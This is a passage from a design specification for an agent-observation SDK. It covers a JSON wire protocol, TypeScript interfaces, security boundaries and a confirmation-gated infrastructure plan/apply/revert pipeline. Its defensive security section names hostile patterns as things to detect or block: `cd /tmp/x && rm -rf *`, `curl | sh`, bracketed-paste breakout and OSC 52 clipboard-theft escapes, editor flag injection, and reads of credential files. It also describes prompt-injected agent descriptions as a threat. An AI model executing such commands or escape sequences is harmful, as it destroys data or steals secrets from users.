    drives plan/confirm/apply. Built in slice 2; the contract is §3.3.1.
  - Every `--json` response and every wire response carries `"schema": "agentic/1"`. The wire
    types live in `@agentic-sdk/core` (`wire.ts`). A JSON Schema generated from them, the
    contract for Python, Java, and shell callers, is not published yet (§7.4).

#### 3.3.1 The `ae serve --stdio` Wire (as built, slice 2)

One JSON object per line in each direction, UTF-8, split on `0x0A`:

```text
-> {"id": 7, "method": "execute", "params": {"ref": {...}}}
<- {"schema": "agentic/1", "id": 7, "ok": true, "result": {"result": {"ok": false, "reason": "needs_confirmation", ...}}}
<- {"schema": "agentic/1", "id": null, "ok": false, "error": {"code": "parse_error", "message": "..."}}
```

- **The envelope is bespoke, not JSON-RPC, on purpose.** `ok: false` is transport only: the
  request never reached the code that would answer it. An `ExecuteResult`, refusals included,
  always travels as `ok: true`. A client library that turns protocol errors into exceptions
  therefore cannot lose `needs_confirmation`, `plan_drifted` or an `apply_failed` receipt in a
  `catch`. A line carrying a `jsonrpc` key is refused, so nobody mistakes the one for the other.
- **Two rules a client can rely on.** Every accepted request gets exactly one response line
  carrying its `id` (a string of 1 to 128 characters or a safe integer, echoed with its type).
  A response with `id: null` means the connection is ending because the server could not tell
  what it was sent; anything still unanswered never ran.
- **Methods:** `hello`, `sessions`, `commands`, `explain`, `output`, `doctor`, `infra.status`
  and `execute`. The read methods share `packages/cli/src/queries.ts` with `ae <verb> --json`,
  so both print the same bodies. Params are checked against a per-method table: a missing,
  mistyped or unknown param is `bad_params`.
- **A request names no paths.** A session is named by id or id prefix (`[A-Za-z0-9._-]`, no
  separators), `doctor` takes `recent: N` and not a file, and `ae infra init`, which binds a
  stack to a spec directory, is not a method at all. Responses can still show one (a plan's
  `specPath`, a stack's `specRoot`): the parent is local and already trusted with them.
- **Mutation authority is fixed at spawn.** A server started without `--allow` carries reads
  and the read-only ops (`diff`, `infra_plan`, `infra_drift`). A mutating op runs only if the
  parent named it (`--allow infra_apply,infra_revert`); otherwise `execute` answers
  `not_permitted`. No message changes the set, there is no wildcard, and `hello` reports it. An
  op this build does not know is `bad_params` and never reaches the authority. `--allow` only
  opens the door: every gate of §3.6.1 still runs behind it.
- **Limits** (reported by `hello`): request lines up to 1 MiB, 64 requests accepted and not yet
  answered, response lines up to 8 MiB. A larger result is `result_too_large`, naming `limit` as
  the way out. When 64 requests are in flight, or 8 MiB of responses are unwritten, the server
  stops reading. It never drops a request or a response.
- **Order.** Requests are dispatched in arrival order. Reads answer in that order; `execute`
  is asynchronous, so its answer can arrive after later reads. Match by `id`. Two requests in
  flight under one `id` end the connection (`duplicate_id`).
- **A line the server cannot attribute to a request ends the connection:** bytes that are not
  UTF-8 JSON, an unusable `id`, a line over the limit, input that ends mid-line, a duplicate
  `id`. The server writes one `id: null` response and exits 65. Requests that arrived whole
  before the bad line still run, in order.

**Stopping.** "Dies with its parent" means: it accepts nothing more, and exits once every
apply it claimed has an outcome in the ledger. It never abandons a claimed apply to exit sooner
(§3.6.1, the claim is the point of no return).

| The parent...                                    | Request not started      | Started, nothing claimed | Claimed apply                                                                   | Exit     |
| :----------------------------------------------- | :----------------------- | :----------------------- | :------------------------------------------------------------------------------ | :------- |
| closes the server's stdin (end of input)         | runs                     | runs                     | runs to its outcome                                                             | 0        |
| sends SIGTERM, SIGINT or SIGHUP                  | answered `shutting_down` | refused `cancelled`      | runs to its outcome and is answered                                             | 128 + n  |
| sends a second signal                            |                          |                          | provider asked to stop at a safe point; `apply_failed`, ledger `interrupted`    | 128 + n  |
| stops reading, or closes the server's stdout     | never runs               | refused `cancelled`      | runs to its outcome; the ledger is the answer                                   | 74       |
| dies with the pipes held open by another process | never runs               | refused `cancelled`      | runs to its outcome (a 1s parent-pid watchdog notices)                          | 74       |
| sends a line that is not the protocol            | never runs               | refused `cancelled`      | runs to its outcome                                                             | 65       |
| (server bug: uncaught exception)                 | answered `shutting_down` | refused `cancelled`      | runs to its outcome                                                             | 70       |
| SIGKILLs the server                              |                          |                          | the provider finishes alone; the stack is owned until it exits, then `in_doubt` | (killed) |

### 3.4 Exact TypeScript Interfaces

#### A. Core Facts (`@agentic-sdk/core` — `model.ts` & `fold/events.ts`)

```ts
export const SCHEMA_VERSION = 'agentic/1' as const;

// Harness = who authors the transcript (never 'herdr', 'pty', or 't3')
export type Harness = 'claude' | 'codex' | 'antigravity';

export type SessionUri = string & { readonly __brand: 'SessionUri' };
export type SlotUri = string & { readonly __brand: 'SlotUri' };

export interface ItemRef {
  session: SessionUri;
  turnId: string;
  itemId: string;
}

export type Liveness = 'active' | 'abandoned';
export type Evidence = 'native' | 'hook' | 'lsof' | 'argv' | 'parsed' | 'inferred';

export type Lineage =
  | { kind: 'root' }
  | { kind: 'subagent'; parent: ItemRef; role?: string }
  | { kind: 'fork'; of: SessionUri; inheritedThroughItemId?: string }
  | {
      kind: 'continuation';
      of: SessionUri;
      cause: 'clear' | 'resume' | 'handoff';
      evidence: Evidence;
    };

// Wire-safe opaque handle — NEVER carries raw filesystem paths (C1)
export type BlobPart = 'stdout' | 'stderr' | 'merged' | 'diff' | 'image' | 'raw';
export interface BlobHandle {
  sessionUri: SessionUri;
  itemId: string;
  part: BlobPart;
}

export type CommandPhase =
  | { phase: 'awaiting_approval' }
  | { phase: 'running'; background: boolean }
  | {
      phase: 'settled';
      outcome: 'ok' | 'failed' | 'denied' | 'interrupted';
      exitCode: number | null;
      exitEvidence: 'native' | 'parsed' | 'none';
      background: boolean;
    }
  | { phase: 'unresolved' }; // later turn opened or session ended with no result

export interface OutputFact {
  streams: 'split' | 'merged';
  source: 'transcript' | 'hook_clipped';
  sourceComplete: boolean; // false = harness/hook clipped & no spillover file
  stdoutUnits?: number; // UTF-16 code units (language-only ES2023)
  stderrUnits?: number;
  mergedUnits?: number;
  hasAnsi?: boolean;
  hasSpillover?: boolean;
  emptyExpected?: boolean;
  handle?: BlobHandle;
}

export interface CommandFact {
  kind: 'command';
  ref: ItemRef;
  liveness: Liveness;
  atMs: number;
  durationMs: number | null;
  raw: { argv?: string[]; shell?: string }; // verbatim harness payload
  command: string; // wrapper (e.g. zsh -lc) unwrapped
  cwd: string | null; // normalized POSIX path
  explicitDescription?: string; // Claude Bash.description / Agy toolSummary
  commentaryItemId?: string; // set ONLY if exactly 1 command follows it
  state: CommandPhase;
  output: OutputFact;
  note?: string;
}

// Deduplicated ToolKind (removed execute, agent, ask — each has its own TurnItemFact)
export type ToolKind =
  'read' | 'edit' | 'delete' | 'move' | 'search' | 'think' | 'fetch' | 'mcp' | 'other';

export interface FileLocation {
  path: string;
  line?: number;
  endLine?: number;
}

export interface InfraPlanChange {
  address: string;
  action: 'create' | 'update' | 'delete' | 'replace' | 'adopt';
  summary?: string; // names what changes, never a value
}

export interface InfraPlanArtifact {
  kind: 'infra_plan';
  id: string;
  producedBy?: ItemRef; // absent when `ae infra plan` made it, not a transcript item
  fidelity: 'exact' | 'glance';
  provider: 'opentofu' | 'terraform' | 'cockpit-svc' | string;
  stack: string;
  specPath: string; // display only; the authority resolves the spec root from its registry
  planHash: string; // bound into the infra_apply op to reject stale/drifted plans
  stateVersion: number; // ledger sequence of the stack when planned; apply binds it too
  summary: { add: number; change: number; destroy: number };
  changes: InfraPlanChange[];
  reversible: boolean; // spec-reversible: a prior revision exists and nothing is deleted
  irreversible: string[]; // addresses whose delete/replace makes it not reversible
}

export type Artifact =
  | {
      kind: 'file_change';
      id: string;
      producedBy: ItemRef;
      fidelity: 'exact' | 'glance';
      path: string;
      changeKind: 'create' | 'modify' | 'delete' | 'rename';
      oldPath?: string;
      unifiedDiff?: string;
      diffHandle?: BlobHandle;
    }
  | {
      kind: 'file_touch';
      id: string;
      producedBy: ItemRef;
      fidelity: 'exact' | 'glance';
      location: FileLocation;
      access: 'read' | 'search' | 'mention';
    }
  | {
      kind: 'image';
      id: string;
      producedBy: ItemRef;
      fidelity: 'exact' | 'glance';
      mimeType: string;
      caption?: string;
      handle: BlobHandle;
    }
  | InfraPlanArtifact;

export interface ToolCallFact {
  kind: 'tool_call';
  ref: ItemRef;
  liveness: Liveness;
  atMs: number;
  durationMs: number | null;
  toolName: string;
  toolKind: ToolKind;
  title: string;
  locations: FileLocation[];
  state: CommandPhase;
  output: OutputFact;
  artifacts?: Artifact[];
}

export interface AssistantMessageFact {
  kind: 'assistant_message';
  ref: ItemRef; // itemId = `<message.id>#<blockIndex>`
  liveness: Liveness;
  atMs: number;
  text: string;
  phase: 'final_answer' | 'commentary' | 'away_summary' | 'unknown';
}

export interface ReasoningFact {
  kind: 'reasoning';
  ref: ItemRef;
  liveness: Liveness;
  atMs: number;
  summary?: string;
  durationMs?: number;
}

export interface ApprovalFact {
  kind: 'approval';
  ref: ItemRef;
  liveness: Liveness;
  atMs: number;
  promptKind: 'permission' | 'question' | 'auth';
  question: string;
  promptHash: string;
  options?: Array<{ id: string; label: string; risky?: boolean }>;
  resolution?: 'allow_once' | 'allow_always' | 'reject_once' | 'reject_always' | 'answered';
}

export interface SubagentFact {
  kind: 'subagent';
  ref: ItemRef;
  liveness: Liveness;
  atMs: number;
  childSessionUri?: SessionUri;
  role?: string;
  description: string;
  state: CommandPhase;
}

export interface CompactionFact {
  kind: 'compaction';
  ref: ItemRef;
  liveness: Liveness;
  atMs: number;
  logicalParentId?: string;
  preTokens?: number;
}

export type TurnItemFact =
  | CommandFact
  | ToolCallFact
  | AssistantMessageFact
  | ReasoningFact
  | ApprovalFact
  | SubagentFact
  | CompactionFact;

export interface TokenUsage {
  inputTokens: number;
  outputTokens: number;
  cacheReadTokens?: number;
  cacheWriteTokens?: number;
  reasoningTokens?: number;
  costUsd?: number;
  messageIds: string[]; // exposed for cross-file fork deduplication (H6)
}

export interface TurnFact {
  id: string; // native opening prompt UUID (non-positional, M4)
  session: SessionUri;
  ordinal: number; // display ordinal, recomputed on projection
  liveness: Liveness;
  status: 'in_progress' | 'completed' | 'aborted' | 'interrupted' | 'error';
  startedAtMs?: number;
  endedAtMs?: number;
  prompt?: {
    text: string;
    source: 'typed' | 'queued' | 'suggestion' | 'voice' | 'unknown';
  };
  itemIds: string[];
  finalAnswerItemId?: string;
  usage?: TokenUsage;
}

export interface SessionFact {
  uri: SessionUri;
  harness: Harness;
  nativeId: string;
  title: {
    text: string;
    source: 'custom' | 'agent_name' | 'ai' | 'tab' | 'first_prompt' | 'last_prompt' | 'fallback';
  };
  cwd: string;
  git?: { branch?: string; commit?: string; worktreeRoot?: string };
  lineage: Lineage;
  createdAtMs?: number;
  lastActivityMs?: number; // last conversation row timestamp, NEVER stat.mtime
}

export interface Clock {
  ms: number;
  evidence: 'hook' | 'transcript' | 'observed';
  errorMs: number;
}

export type Attention =
  | { state: 'working' | 'idle' | 'done' | 'error' | 'ended'; since: Clock; turnCount: number }
  | {
      state: 'blocked';
      since: Clock;
      turnCount: number;
      kind: 'permission' | 'question' | 'auth';
      prompt?: string;
      approvalItemId?: string;
    };

export interface Binding {
  slot: SlotUri;
  session: SessionUri;
  epoch: number; // monotonic per-slot rebind counter
  fromMs: number;
  toMs?: number;
  evidence: Evidence;
}

export interface FoldDiagnostics {
  lines: number;
  consumed: number;
  ignoredKnown: number;
  unknown: number;
  malformed: number;
  pendingPartial: number; // conservation: consumed+ignoredKnown+unknown+malformed+pendingPartial === lines
  adoptedParents: number;
  oversizedEnvelopeOnly: number;
  droppedByType: Record<string, number>;
  unknownByType: Record<string, number>;
}

export type FoldEvent =
  | { t: 'session'; session: SessionFact }
  | { t: 'turn'; turn: TurnFact } // upsert by id; carries active <-> abandoned flips
  | { t: 'item'; item: TurnItemFact } // upsert by ref.itemId
  | { t: 'diag'; diag: FoldDiagnostics };

export interface Fold<S> {
  init(): S;
  push(state: S, line: string, pos: { offset: number; length: number }): FoldEvent[];
  snapshot(state: S): string;
  restore(json: string): S;
}
```

#### B. Pure Views (`@agentic-sdk/core` — `view.ts`, `shell.ts`, `sanitize.ts`, `uri.ts`)

```ts
export type WhatItIsSource = 'agent_claim' | 'commentary' | 'grammar' | 'none';
export type CommandRisk = 'read' | 'mutating' | 'destructive' | 'unknown';

export interface CommandView {
  ref: ItemRef;
  atMs: number;
  durationMs: number | null;
  liveness: Liveness;
  state: CommandPhase;
  command: string; // raw runnable command — ALWAYS what copyCommand copies
  label: string; // 1-line compact display (leading cd stripped)
  effectiveCwd: string | null; // stripped leading `cd <dir>` resolved against fact.cwd
  program: string; // binary past sudo/env/cd/timeout/guards
  subcommand: string | null;
  chainedSegments: number; // >1 or $() appends "(+N chained)" to label/whatItIs
  whatItIs: { text: string; source: WhatItIsSource }; // display-only; NEVER drives safety
  risk: CommandRisk; // conservative; 'unknown' treated as destructive
  riskReasons?: string[]; // e.g. ['imperative_infra_mutation']
  note?: string;
}

export interface OutputText {
  stdout?: string;
  stderr?: string;
  merged?: string;
}

export interface OutputView {
  streams: 'split' | 'merged';
  source: 'transcript' | 'hook_clipped';
  preview: string;
  stdoutPreview?: string;
  stderrPreview?: string;
  shownUnits: number;
  totalUnits?: number;
  complete: boolean; // true ONLY when sourceComplete && !truncatedByPreview
  truncatedByPreview: boolean;
  sourceComplete: boolean;
  fullHandle?: BlobHandle;
}

export interface HookCommandInput {
  sessionUri: SessionUri;
  turnId: string;
  itemId: string;
  atMs: number;
  toolName: string;
  rawInput: unknown;
  rawOutput?: unknown;
  commentary?: string;
}

export declare function describeCommand(fact: CommandFact, commentary?: string): CommandView;
export declare function projectOutput(
  fact: OutputFact,
  text: OutputText,
  opts?: { preset?: 'row' | 'detail'; budgetUnits?: number; stripEscapes?: boolean }
): OutputView;
export declare function riskOf(command: string): CommandRisk;
export declare function normalizeHookCommand(input: HookCommandInput): {
  fact: CommandFact;
  view: CommandView;
  output: OutputView;
};
export declare function sanitizeDisplayText(text: string): string;
export declare function redactForEgress(text: string): { text: string; redactions: number };
```

#### C. Capability & Action Layer (`@agentic-sdk/core` `actions.ts` + `@agentic-sdk/node` `execute.ts`)

```ts
export type RuntimeCap =
  | 'readTurns'
  | 'readCommands'
  | 'readOutput'
  | 'lastAnswer'
  | 'diff'
  | 'focus'
  | 'send'
  | 'interrupt'
  | 'approve'
  | 'resume'
  | 'fork'
  | 'infraPlan'
  | 'infraApply'
  | 'infraRevert'
  | 'infraDrift';

export type SurfaceCap =
  'clipboard' | 'blobFetch' | 'openFile' | 'diffView' | 'paneFocus' | 'shareUrl' | 'voiceTts';

export type ActionId =
  | 'copyCommand'
  | 'copyOutput'
  | 'copyRawOutput'
  | 'explain'
  | 'open'
  | 'diff'
  | 'lastAnswer'
  | 'focus'
  | 'send'
  | 'interrupt'
  | 'approve'
  | 'resume'
  | 'fork'
  | 'shareLink'
  | 'infraPlan'
  | 'infraApply'
  | 'infraRevert'
  | 'infraDrift';

export type Op =
  | { op: 'send'; text: string; sendId: string }
  | { op: 'interrupt' }
  | { op: 'approve'; approvalItemId: string; promptHash: string; optionId: string }
  | { op: 'diff'; scope: 'session_patches' | 'worktree' }
  | { op: 'resume'; prompt?: string }
  | { op: 'fork'; fromTurnId?: string }
  // One home per fact: the stack is on the target, the hash and revision are on the op.
  // Provider and spec path never cross the wire (§3.6.1).
  | { op: 'infra_plan' }
  | { op: 'infra_apply'; planHash: string }
  | { op: 'infra_revert'; targetRevision: number; inversePlanHash?: string }
  | { op: 'infra_drift' };

export type InvokeTarget =
  | { slot: SlotUri; expectSession: SessionUri; epoch: number } // send, interrupt, approve
  | { session: SessionUri } // diff, resume, fork
  | { stack: string }; // infraPlan/Apply/Revert/Drift; a registered stack id, never a path

// Wire-safe mutation reference — safety is NEVER trusted from the client (C2)
export interface ActionRef {
  actionId: ActionId;
  subject: ItemRef | SessionUri | StackUri; // StackUri = `infra://stack/<id>`
  target: InvokeTarget;
  op: Op;
  stateVersion: number; // version of the target's authority-owned state (ledger seq for a stack)
  argsHash: string; // display tag only; the authority never compares it
  confirmToken?: string; // server-issued one-time token for destructive ops
}

export type ActionEffect =
  | { kind: 'copy'; inline: string; fullHandle?: BlobHandle; complete: boolean; raw?: boolean }
  | { kind: 'open_location'; path: string; line?: number; endLine?: number }
  | { kind: 'navigate'; target: SessionUri | SlotUri; fallbackCopyText: string }
  | { kind: 'present_text'; title: string; text: string; spokenText?: string }
  | { kind: 'invoke'; ref: ActionRef; cliArgv: string[] }; // argv[], NEVER a shell string

export interface Safety {
  readOnly: boolean;
  destructive: boolean;
  idempotent: boolean;
  requiresConfirmation: boolean;
}

export type RefusalCode =
  | 'no_binding'
  | 'stale_binding'
  | 'owned_elsewhere'
  | 'prompt_open'
  | 'composer_dirty'
  | 'needs_confirmation'
  | 'stale_state' // another apply landed since the ref was made
  | 'plan_drifted' // a fresh plan no longer matches the bound planHash
  | 'spec_dirty' // a revert would overwrite spec edits no revision holds
  | 'plan_failed' // the provider could not plan; nothing changed
  | 'unsupported';

export interface ActionDescriptor {
  id: ActionId;
  label: string;
  subject: ItemRef | SessionUri;
  availability: { ok: true } | { ok: false; reason: RefusalCode };
  effect: ActionEffect;
}

export type Receipt =
  | { status: 'delivered'; prompt: ItemRef }
  | { status: 'queued' }
  | { status: 'unconfirmed'; sendId: string }
  | InfraReceipt;

export interface InfraReceipt {
  status: 'applied' | 'apply_failed';
  stack: string;
  seq: number; // the ledger sequence the authority claimed
  kind: 'apply' | 'revert';
  planHash: string;
}

// A refusal never carries a receipt: nothing was claimed and nothing ran. Once a ledger
// sequence is claimed the result always carries one, including when the provider fails.
export type ExecuteResult =
  | { ok: true; receipt?: Receipt; data?: unknown }
  | {
      ok: false;
      reason: RefusalCode;
      successorUri?: SessionUri;
      confirmToken?: string;
      detail?: string;
      data?: unknown; // e.g. the plan as it is now, on plan_drifted / needs_confirmation
    }
  | { ok: false; reason: 'apply_failed'; receipt: InfraReceipt; detail: string };

export declare function safetyOf(effect: ActionEffect): Safety; // static lookup table
export declare function resolveActions(ctx: {
  session: SessionFact;
  binding?: Binding;
  attention?: Attention;
  command?: { fact: CommandFact; view: CommandView; output: OutputView };
  runtimeCaps: ReadonlySet<RuntimeCap>;
  surfaceCaps: ReadonlySet<SurfaceCap>;
  stateVersion: number;
}): ActionDescriptor[];

// @agentic-sdk/node — the ONLY place execution authority lives
export declare function execute(ref: ActionRef): Promise<ExecuteResult>;
```

### 3.5 Security & Trust Boundaries

1. **Server-Internal `BlobRef` vs Wire `BlobHandle` (C1):** Clients never see or supply filesystem
   paths. A browser or PWA sends `BlobHandle { sessionUri, itemId, part }`; `@agentic-sdk/node`'s
   `BlobStore` re-derives the internal `BlobRef` (`file` spillover or `jsonl_slice { path,
lineOffset, lineLength, rowUuid, jsonPointer, fingerprint }`) from its own fold, canonicalizes
   via `fs.realpathSync`, verifies strict containment inside registered transcript roots (blocking
   `~/.codex/auth.json` and `tool-results/` symlinks), and checks `rowUuid` before returning text
   (rescanning on mismatch or returning `{ ok: false, reason: 'gone' }`).
2. **Mandatory Escape & Bidi Sanitizer (H2):** `sanitizeDisplayText()` strips C0 controls (except
   `\n` and `\t`), C1 controls (`0x80–0x9F`), CSI/OSC/ESC sequences (blocking `ESC[201~`
   bracketed-paste breakout injection, OSC 52 clipboard theft, and OSC 8 fake hyperlinks), and
   Unicode bidi overrides (`U+202A–202E`, `U+2066–2069`, `U+200E`, `U+200F`, `U+061C`). Runs by
   default on every `copy.inline` and human-readable CLI output; verbatim bytes require explicit
   `copyRawOutput` / `--raw`. Styled ANSI output is emitted as structured segments, never HTML.
3. **Verbatim Local Copy vs Egress-Only Redaction (M5):** Transcript facts and local clipboard
   copies remain verbatim on secrets so engineers can paste commands/tokens locally. Crossing an
   external trust boundary (`shareLink`, exports, Slack, push notifications, `spokenText` read
   aloud) runs `redactForEgress()` by default and records `redaction: 'applied'`.
4. **Root-Confined `open_location` (H7):** Editor opens resolve `fs.realpathSync`, assert prefix
   containment within the worktree root captured at session start, allow regular files only (never
   LaunchServices `open` on `.command`/`.inetloc`), and pass `--` before the path in editor `argv`
   (defeating `--extensions-dir=...` flag injection).
5. **Display-Only `whatItIs` vs Conservative `riskOf` (§2.3):** `whatItIs` is display-only—87.8% of
   Claude descriptions are model-authored (`source: 'agent_claim'`) and attacker-steerable under
   prompt injection. `copyCommand` ALWAYS copies raw `command` (never `label`); stripped leading
   `cd` surfaces as `effectiveCwd` so `cd /tmp/x && rm -rf *` never appears scoped to the repo
   root; chained commands (`&&`, `;`, `|`, `$(...)`) append `(+N chained)`. `riskOf(command)` is a
   separate linear-time conservative classifier (capped at 8 KiB) where any unparsed construct,
   command substitution, shell pipe (`curl | sh`), heredoc body, or dotfile/absolute redirect maps
   to `'destructive'` or `'unknown'` (treated as destructive).
6. **Zero Trust in Wire Safety Flags (C2):** `ActionEffect` carries no mutable `safety` booleans
   and no interpolated shell `cliFallback` strings (only `cliArgv: string[]`). `@agentic-sdk/node`
   recomputes `safetyOf(effect)` and verifies `stateVersion`, `approvalItemId`, `promptHash`,
   `planHash`, and `argsHash` atomically inside `execute()`.

### 3.6 Infrastructure-as-Code Operations (Invariant #13: Never Willy-Nilly)

> _"That's just like a core thing that I think people should do, they shouldn't just let their
> agent just do everything willy-nilly."_ — Nathan (voice direction, 2026-11-25, `t1tv`)

Agents MUST NOT mutate infrastructure imperatively. Every infrastructure change—cloud budgets, API
enablement, datasets, DNS records, `launchd` services, and listening ports—goes through declarative
desired-state specs with first-class **plan, apply, revert, and drift** operations:

| ActionId          | `Op`                 | Safety (`safetyOf`)                                                  | Contract & Guardrail                                                                                                                                                                                                                                                       |
| :---------------- | :------------------- | :------------------------------------------------------------------- | :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **`infraPlan`**   | `op: 'infra_plan'`   | `readOnly: true`, `idempotent: true`, `sideEffect: 'process_exec'`   | Diffs declarative desired spec against observed live state. Emits `InfraPlanArtifact` (`provider`, `stack`, `specPath`, `planHash`, `stateVersion`, `summary: { add, change, destroy }`, `changes`, `reversible`, `irreversible`).                                         |
| **`infraApply`**  | `op: 'infra_apply'`  | `readOnly: false`, `destructive: true`, `requiresConfirmation: true` | **Fail-closed:** `ActionRef` binds exact `planHash` + `stateVersion` (plus server-issued one-time `confirmToken`). If live state or the spec changed since planning, `@agentic-sdk/node` refuses with `plan_drifted` / `stale_state` rather than applying a surprise diff. |
| **`infraRevert`** | `op: 'infra_revert'` | `readOnly: false`, `destructive: true`, `requiresConfirmation: true` | First-class undo: converge live state to the spec of ledger revision N. Step 1 restores that spec and returns the plan plus a `confirmToken`; step 2 applies it through the same gates as `infraApply`. A revert is itself a new forward revision.                         |
| **`infraDrift`**  | `op: 'infra_drift'`  | `readOnly: true`, `idempotent: true`                                 | Compares declared desired spec against live observed state and surfaces out-of-band or imperative drift before the next plan/apply.                                                                                                                                        |

#### 3.6.1 The Authority Gate Pipeline (as built, slices 1 and 2)

`execute(ActionRef)` in `@agentic-sdk/node` (`src/authority/execute.ts`) is the one place a
mutation can happen. It is implemented for the four infra ops; session ops (`send`, `approve`,
`resume`, ...) refuse `unsupported` until their own slices. Every mutating op runs the same
gates, in this order:

| Gate | Check                                                                                                                                                              | Refusal                                |
| :--- | :----------------------------------------------------------------------------------------------------------------------------------------------------------------- | :------------------------------------- |
| G1   | The stack is registered server-side (`ae infra init`). The wire names a stack id, never a provider or path.                                                        | `unsupported`                          |
| G2   | No other writer is mid-apply: not this process, not another, not a provider that outlived its writer. A sequence left `in_doubt` gets an `unknown` outcome first.  | `owned_elsewhere`                      |
| G3   | `ref.stateVersion` equals the sequence of the last ledger intent (not the last success: failed and crashed applies move live state too).                           | `stale_state`                          |
| G4   | A presented `confirmToken` is consumed (unlinked) before anything else, so it is spent whatever happens next.                                                      | (falls to G5)                          |
| G5   | Plan again, with the spec digest read before and after the provider runs. The fresh `planHash` must equal the one in the op. A stored plan file is never trusted.  | `plan_drifted` + the plan as it is now |
| G6   | An empty plan returns `ok` and leaves no ledger record. Without a valid token for exactly this (stack, op kind, planHash, stateVersion, targetRevision), mint one. | `needs_confirmation` + `confirmToken`  |
| X    | The last moment a cancel counts. A caller that went away while the plan ran gets no intent written in its name.                                                    | `cancelled`                            |
| C    | Snapshot the spec, then create `ledger/<seq>.intent.json` exclusively.                                                                                             | `stale_state`                          |
| A    | `provider.apply(handle)`: exactly the planned change set, or fail.                                                                                                 | `apply_failed` + receipt               |
| O    | Create `ledger/<seq>.outcome.json` (`applied` or `failed`).                                                                                                        |                                        |

- **The claim (C) is the point of no return.** `execute(ref, { cancel, interrupt })` takes two
  signals, and they mean different things because the two halves of the pipeline do. Before the
  claim nothing has happened, so `cancel` is honoured at every step: it stops a plan in progress
  (a plan changes nothing, so it is interrupted and then killed), and the request is refused
  `cancelled` with no ledger record. A cancel that arrives before the request starts does not
  spend the confirm token; one that arrives during the re-plan does, because G4 already ran.
  After the claim `cancel` is ignored: the authority owes the ledger an outcome. `interrupt`
  is the only thing that reaches a running apply. It sends the provider one SIGINT and then
  waits, however long that takes, and never escalates to a kill. The result is `apply_failed`
  with a receipt and an outcome of `failed` plus `interrupted: true`; whatever had changed
  stays changed. Stopping is first safe, then honest, and never fast.
- **One lane per stack, per process.** Everything that runs the provider on a stack goes through
  one queue in arrival order, so two requests never plan in one working directory at once.
  Reads (plan, drift) wait their turn. A second mutation does not wait: it would only queue to
  be told its state version is stale, so it is refused `owned_elsewhere` at once, before it
  plans or spends a token. `status()` takes no lane and runs no provider.
- **Providers run isolated** (`src/infra/run.ts`). The binary gets its own session and process
  group, so a Ctrl-C or hangup aimed at the caller's group never reaches it by accident. Its
  stdout and stderr go to 0600 files, not pipes: a child writing to a pipe dies of SIGPIPE when
  its reader is killed, which would turn "the writer died" into "the apply died halfway". The
  call resolves only when the child has exited. A Terraform apply therefore survives a
  SIGKILLed `ae` and finishes on its own, state lock released.
- **A provider can outlive its writer, so its pid is in the ledger too.** As soon as the apply's
  process exists, `ledger/<seq>.child.json` records its pid and start time. The head of a stack
  is one of:

  | Head          | Meaning                                                                                                                  |
  | :------------ | :----------------------------------------------------------------------------------------------------------------------- |
  | `none`        | No revision yet.                                                                                                         |
  | `applied`     | The last sequence has an `applied` outcome.                                                                              |
  | `failed`      | The last sequence has a `failed` outcome. Some resources may have changed.                                               |
  | `in_progress` | No outcome, and the writer or the provider it started is alive (pid and start time both match). Mutations are refused.   |
  | `in_doubt`    | No outcome, and both are gone. Live state is the truth; the ledger does not know it.                                     |
  | `unknown`     | A later mutator found the sequence `in_doubt` and recorded that before doing anything else. Reads never write a verdict. |

  A pid alone proves nothing after a reboot or a wrap, so liveness is pid plus the start time
  `ps` reports; with no start time on record, a live pid counts as alive, because refusing a
  second writer is the safe mistake.

- **The intent says who asked.** It carries `origin { surface, ppid }` (`cli`, `serve-stdio`,
  or an embedder's name, plus the process that spawned it) and `confirm { mintedAtMs,
consumedAtMs }`. No gate reads either. They are for the audit: a confirmation consumed a
  millisecond after it was minted was not read by a person, and this is where that shows.
- **Ledger records are durable before they count.** Each is written to a temp file, fsynced,
  hard-linked into place (exclusive and atomic at once), and the directory is fsynced after.

- **`planHash`** is an HMAC-SHA256, under a per-stack 0600 key, of `{provider, stack,
specDigest, changes[{address, fingerprint}]}`. Both halves are needed. The spec digest
  (length-prefixed path and bytes of every spec file) sees edits that produce no resource diff
  yet. The change fingerprints (sha256 of each unredacted change, `before` state and unknown
  markers included) see live state and `TF_VAR_*` moving under an unchanged spec. Real secret
  values are hashed, never displayed; the HMAC keeps the hash from being a guessing oracle.
- **The exclusively created intent record is the lock, the write-ahead log and the version bump
  in one.** There is no lock file and no timeout. An intent with no outcome whose writer and
  provider are both gone is `in_doubt`; old refs are already stale, and the next plan diffs
  against live state, so it is true by construction.
- **What the confirm token proves:** that what was confirmed is what runs. It does not prove a
  human was present; that is the surface's job. There is no `--yes` and no `-auto-approve`.
- **Revert means "converge to the spec of revision N", not "undo apply N+1":** out-of-band
  changes make an inverse delta unknowable. The spec of every revision is snapshotted
  (content-addressed) into the intent before the apply runs. Step 1 writes revision N's files
  back into the spec root, refusing `spec_dirty` unless some revision already holds the working
  spec. The authority never makes a git commit: the restored spec shows up as a working-tree
  diff for its owner to commit. A declined revert is backed out by reverting to the head
  revision. There is no spec before revision 1, so `targetRevision: 0` is `unsupported`;
  destroy is a separate future op.
- **`reversible`** is spec-reversible only: a prior revision exists and no change deletes or
  replaces. It is a warning on the confirmation, with the offending addresses in
  `irreversible`; it says nothing about data a deleted resource held.
- **Drift vs pending:** a non-empty plan is `drifted` only when the working spec is the one
  last applied. Otherwise it is `pending`, the owner's own unapplied edit.
- **`InfraProvider` seam** (`src/infra/provider.ts`): `specFiles`, `plan(specRoot, cancel)`,
  `apply(handle, { interrupt, onChild })`, `discard`, optional `init`. Drift and revert are not provider verbs; the authority composes
  them from `plan`, `apply` and the ledger, so no provider can define undo as teardown. The
  Terraform/OpenTofu provider drives saved plan files (`plan -out`, `show -json`,
  `apply <planfile>`) with `TF_CLI_ARGS*` and `TF_WORKSPACE` stripped. Its spec allowlist is
  `*.tf`, `*.tf.json`, `*.tfvars[.json]` and `.terraform.lock.hcl`; state files and
  `.terraform/` are never snapshotted or restored.
- **State on disk:** `$AGENTIC_STATE_DIR` (default `~/.agentic/state`) `/infra/<stack>/`
  holds `stack.json`, `hmac.key`, `confirm.json` (one outstanding token), `blobs/` and
  `ledger/` (`<seq>.intent.json`, `<seq>.child.json`, `<seq>.outcome.json`, sequence
  zero-padded to six digits).
- **Action descriptors** (`resolveInfraActions`) carry `cliArgv` of `['ae','infra',...]`, never
  a raw `terraform` or `cockpit-svc` argv: advertising the imperative bypass would contradict
  Invariant #13.

Known limits: liveness is judged on one host, so a state dir shared between machines (NFS, a
synced folder) is not supported; an interrupt asks once and then waits, so a provider that
